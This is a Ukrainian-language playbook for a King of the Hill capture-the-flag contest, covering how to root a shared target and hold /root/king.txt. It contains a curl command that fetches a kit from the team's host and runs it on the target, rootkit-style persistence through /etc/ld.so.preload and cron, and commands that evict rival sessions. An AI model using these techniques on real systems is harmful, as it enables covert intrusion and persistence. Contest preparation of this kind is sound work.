# PLAYBOOK — BEST CTF '26, King of the Hill

5 етапів × 1 година. 3 команди на **одній** машині. Очки — за володіння `/root/king.txt` (Linux) або еквівалентом (Windows).
Формат: **60% платформа · 30% AI/чесність · 10% поведінка**. Тобто «вкрасти гору і втримати» важить більше, ніж «зайти першим».

---

## 0. Перед стартом (за 30 хв до першого етапу)

```bash
# [Windows] зібрати і доставити
./build.sh --check                      # компіляція + локальні тести (у VM!)
bash scripts/push.sh --dest kali@192.168.157.133 -i /mnt/c/Users/User/.ssh/kali_ctf

# [Kali] доставити сканери
sudo ~/ctf/kothkit/install-tools.sh     # lynis, rkhunter, testssl, dalfox, semgrep, trivy, linpeas
cd ~/ctf/kothkit && ./kothscan.sh -l    # перевірити, що все на місці

# [Windows] вимкнути AI-телеметрію — правило 3.6, 30% балів
#   · закрити VS Code / Cursor / Copilot / будь-які локальні асистенти
#   · у браузері — жодних вкладок з чатами
#   · /etc/hosts на ноутбуці (див. RULES-MAP.md §4)
```

**Адресація (правило 3.2):** наша підмережа `10.8.<G>.x` → наша ціль `10.0.<G>0.10`.
Приклади: `10.8.1.x → 10.0.10.10`, `10.8.2.x → 10.0.20.10`, `10.8.8.x → 10.0.80.10`.
У документах нижче `<G>` — номер нашої групи; підстав його один раз і більше не думай про це.

| наша IP | ціль | чужі (не чіпати) |
|---|---|---|
| `10.8.<G>.x` | `10.0.<G>0.10` | `10.0.<інші>0.10`, `10.8.<інші>.x` |

**Розкладка екрана на етап:**
- ліва половина — `ssh root@10.0.<G>0.10` (робоча сесія);
- права верхня — `kothmon.sh -t 'TEAM'` (дашборд);
- права нижня — термінал для сканів/експлойтів;
- у кишені — `docs/PRIVESC-LINUX.md` відкритий на §0.

---

## 1. Таймлайн етапу (60 хв)

| Час | Дія | Команда / файл | Критерій переходу |
|---|---|---|---|
| 0–2 | **зайти** | `nmap -Pn -sV -sC -p- --min-rate 1000 10.0.<G>0.10` → експлойт відомого софту | є shell |
| 2–5 | **root** | `docs/PRIVESC-LINUX.md` §0 тріаж → §1..N | `id` = uid 0 |
| 5–7 | **взяти гору** | `deploy.sh -t 'TEAM'` | `kingd --status` exit 0 |
| 7–10 | **закріпитись** | `deploy.sh` (cron+preload) + `kgremove` у `/root/.kc` | переживає `chattr -i` |
| 10–40 | **тримати** | `kothmon.sh` + ручні вибивання | гора наша >80% часу |
| 40–55 | **патчити** | `docs/PATCH.md` — закрити вхід, яким ми зайшли | наш експлойт більше не працює |
| 55–60 | **фіксувати** | скрін `kingd --status`, лог `kothmon`, нотатка що зламали | — |

**Головне правило таймлайну:** гора важить більше, ніж ще один сканер. Якщо на 10-й хвилині ми не root — кидай privesc і йди в `PATCH.md`: чужий root коштує нам тих самих очок, що й відсутність свого.

---

## 2. Взяти гору — 3 команди

```bash
# [Target] доставити kit (один раз)
mkdir -p /root/.kc && tar -C /root/.kc -xzf - < <(curl -s http://10.8.<G>.x:8080/kit.tgz)

# [Target] встановити
cd /root/.kc && bash deploy.sh -t 'TEAM'

# [Target] перевірити
/root/.kc/kingd -t 'TEAM' --status        # exit 0 = гора наша
```

Що робить `deploy.sh`:

| Крок | Механізм | Навіщо |
|---|---|---|
| 1 | копіює `kingd, kingguard.so, kgremove, procscan, kothmon.sh` у `/root/.kc` (0700) | один каталог, легко прибрати |
| 2 | пише tag у `/root/king.txt`, `chattr -i -a` перед цим | скидає чужі прапорці |
| 3 | `setsid kingd -t TEAM --interval 100`; pid у `/dev/shm/.kc.pid` | демон тримає гору; pidfile дає чистий `kill`, без `pkill -f`, що матчить чужі шели |
| 4 | `/etc/ld.so.preload → kingguard.so` (можна `--no-preload`) | перехоплює спроби запису в усіх динамічних процесах |
| 5 | `/etc/cron.d/.kc` — `kingd --once` щохвилини | страховка, якщо демона вбили |
| 6 | `kingd --status` | самоперевірка; `held=1` = гора наша |

> Після `deploy.sh` перевір **саме те**, що показує скоринг: `cat /root/king.txt` має містити рівно назву команди, а `lsattr` — `i`/`a`. Якщо `kingd --status` каже `held=1`, а `kothmon.sh` — `[NOT OURS]`, значить тег у `kingd` і в `kingguard.so` розійшлися: `deploy.sh` пише його в `/root/.kc/tag` **і** `/etc/kingguard.tag`, і обидва мають збігатися.

**`chattr +i` — це нормальна механіка KotH, не бан.** Handbook §12 і більшість райтапів роблять саме це. Заборонено інше: зробити файл **нечитабельним** (`chmod 000`, deny-ACE на Read) — тоді скоринг не бачить вмісту й очки не йдуть **нікому**, включно з нами. Див. `RULES-MAP.md` §2, рядок 1.

---

## 3. Тримати гору

### 3.1 Що робить `kingd`

Демон не крутиться в `while(1)` — він спить на `poll()` з inotify і прокидається лише на подію:

1. знімає будь-який bind/overlay-mount з `king.txt` і з `/root` (це трюк kingkit);
2. знімає `FS_IMMUTABLE_FL|FS_APPEND_FL` через `FS_IOC_SETFLAGS`;
3. переписує tag, `fsync`;
4. ставить прапорці назад (`--ro` — ще й bind-mount ro).

Заміряно на тестовому стенді: **10 мс** середня затримка відновлення після чужого запису при `--interval 100`.

### 3.2 Що робить `kingguard.so`

Вантажиться в **кожен** динамічний процес через `/etc/ld.so.preload`:

| Спроба суперника | Результат |
|---|---|
| `echo x > /root/king.txt` | tag переписано нашим, fd віддається `O_RDONLY` → їхній write падає з EBADF |
| `chattr -i /root/king.txt` | `ioctl(FS_IOC_SETFLAGS)` примусово повертає `IMMUTABLE\|APPEND` |
| `rm /root/king.txt` / `mv` | `EPERM` |
| `ln /root/king.txt /tmp/x` | `EPERM` (hardlink на наш inode) |
| `mount --bind /dev/null /root/king.txt` | фальшивий `0`, нічого не монтується |
| `truncate -s0` | `EPERM`, вміст відновлено |
| `chmod / chown / attrib` | ігнорується: права й власник — не наша справа, гарантуємо лише вміст |
| `python3 -c 'open(...,"w")'` | те саме, що `echo` |

Читання **не** підробляється — скоринг бачить справжній inode, mtime і вміст.

### 3.3 Чого `kingguard.so` не вміє

Статичний бінарник його ігнорує. Тому:
- `kingd` — статичний, конкурент не може його захукати;
- `kgremove` — статичний, бо інакше не прибрати чужий preload;
- `procscan` — статичний, бо `ps` і `ls /proc` у захуканій системі брешуть однаково.

### 3.4 Моніторинг

```bash
# [Target] живий дашборд
/root/.kc/kothmon.sh -t 'TEAM'

# [Target] одна сторінка в лог (для cron / після етапу)
/root/.kc/kothmon.sh -l 1 -o /root/.kc/mon.log -t 'TEAM'
```

Секції: `king` (вміст/прапорці/mount) · `who` (сесії + `last`) · `net` (established + listeners) · `proc` (shells, transfers, видалені exe) · `hidden` (PID-и, невидимі для `ps`, + `ld.so.preload` через статичний `kgremove`) · `auth` (Failed/Accepted/new users) · `mounts` · `loot` (SUID за годину, writable PATH-каталоги).

**Чому `hidden` через статичний бінарник:** захукані `ps`/`ls`/`top` показують однаково неправду, тому порівняння їх між собою нічого не знаходить. `procscan --compare` читає `/proc` сирими `getdents64` і порівнює з `ps` — тільки так видно preload-руткіт.

### 3.5 Вибивання суперників — у межах правил

```bash
# [Target] хто сидить
who -u; ss -tnp state established

# [Target] точково, один раз (не цикл!)
pkill -KILL -t pts/3          # тільки якщо pts/3 — чужий shell, перевір who -u

# [Target] прибрати чужу точку входу (це і є справжнє вибивання)
sed -i '/attacker-key/d' /root/.ssh/authorized_keys
crontab -l -u www-data | grep -v 'curl\|wget\|/tmp/' | crontab -u www-data -
find / -xdev -perm -4000 -newer /root/.kc/tag -type f -exec chmod u-s {} \;
```

| Дія | Правило |
|---|---|
| `pkill -t pts/N` один раз | **дозволено** — це і є «перешкоджати з мірою» (3.3) |
| `while true; do pkill ...; done` | ⚠ **бан** 3.3/3.5 — DoS, CPU, ризик вбити скоринг |
| `cat /dev/urandom > /dev/pts/N` | ⚠ **бан** 3.3 — псує термінал, нічого не дає |
| `iptables -A ... -j DROP` | ⚠ **бан** 3.3 — пряма заборона блокувати фаєрволом |
| прибрати чужий `authorized_keys`/cron/SUID | **дозволено** — це патчинг власного хоста (3.3) |
| `rm -rf /tmp/*` | сіра зона — чужа робота, але й наша може бути там. Краще точково |

---

## 4. Патчинг (10% балів за поведінку)

Правило 3.3 прямо заохочує: **закривай дірки, якими зайшли**. Це і бали за поведінку, і захист гори. Повні рецепти — `docs/PATCH.md`. Мінімум на етап:

```bash
# [Target] 1. закрити свій вхід (приклад: web RCE)
#    патч у /var/www/html, не видалення файлу
# 2. перевірити, що сервіс живий
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1/
systemctl is-active <service>
# 3. перевірити, що експлойт більше не працює
#    (той самий запит, що дав shell)
# 4. зафіксувати зміну
echo "$(date -Is) patched <vuln> in <file>" >> /root/.kc/changes.log
```

**Ніколи:** `chmod 000 /root/king.txt` · видаляти файли прапорців · міняти шлях, який читає скоринг · вбивати health-check платформи · перезапускати сервіс у crash-loop.

---

## 5. Windows-гілка

Якщо ціль виявиться Windows — той самий таймлайн, інший інструмент:

```powershell
# [Target] один файл робить і моніторинг, і утримання
.\kothmon.ps1 -Mode monitor -Tag TEAM          # дашборд
.\kothmon.ps1 -Mode hold    -Tag TEAM -Path C:\king.txt
.\kothmon.ps1 -Mode hold    -Undo -Path C:\king.txt   # відкат
```

`-Mode hold` ставить **точкові** deny-ACE (Authenticated Users / Users / INTERACTIVE — тільки Write/Append/Delete), лишаючи `SYSTEM` `FullControl`. Blanket `icacls /deny Everyone:(W)` **не використовувати**: deny перекриває allow для SYSTEM, скоринг перестає читати файл, очки не йдуть нікому.

Деталі: `docs/PRIVESC-WINDOWS.md` (розділи 0–14, K, M).

---

## 6. Між етапами (машина ресетиться)

```bash
# [Kali] що вціліло з нашого kit — зазвичай нічого, /root чистий
# Готуємо заново, але швидше:
tar -C ~/ctf/kothkit -czf ~/ctf/kit.tgz .
# [Target після ресету] одна команда
mkdir -p /root/.kc && tar -C /root/.kc -xzf - < <(curl -s http://10.8.<G>.x:8080/kit.tgz) && cd /root/.kc && bash deploy.sh -t 'TEAM'
```

Чекліст після ресету:
1. `hostname; uname -r` — та сама машина чи ні;
2. `nmap -Pn --top-ports 50` — чи ті самі сервіси;
3. `ls -la /root /root/king.txt` — чи є чужий kit (тоді `kgremove --purge` + `procscan --compare`);
4. `deploy.sh -t 'TEAM'`;
5. `kothmon.sh` — дивитись, хто вже встиг зайти.

---

## 7. Що сказати оргам, якщо спитають

- «Тримаємо `/root/king.txt` через `chattr` і демон — це механіка KotH, файл читається, скоринг працює.»
- «Видаляємо чужі ключі й cron — це патчинг власного хоста, правило 3.3 це заохочує; сервіси не чіпаємо.»
- «Патчимо свій веб-додаток — за правилом 3.3, а не ламаємо його.»
- «Жодного фаєрволу, жодного вбивства сервісів, жодного стосування до прапорців.»
- «На цілі не запускаємо AI-асистентів; підготовчі матеріали — офлайн.»

---

## 8. Файли kit'а

| Файл | Роль | Статичний |
|---|---|---|
| `kingd` | демон-утримувач гори | так |
| `kingguard.so` | LD_PRELOAD-перехоплювач | ні (за визначенням) |
| `kgremove` | зняти чужий preload | так |
| `procscan` | PID-и повз захуканий `ps` | так |
| `kothmon.sh` | дашборд Linux | — |
| `kothmon.ps1` | дашборд + hold Windows | — |
| `deploy.sh` | встановити/зняти kit | — |
| `kothscan.sh` + `summarize.sh` | скан цілі + тріаж | — |
| `push.sh` | доставка на Kali | — |
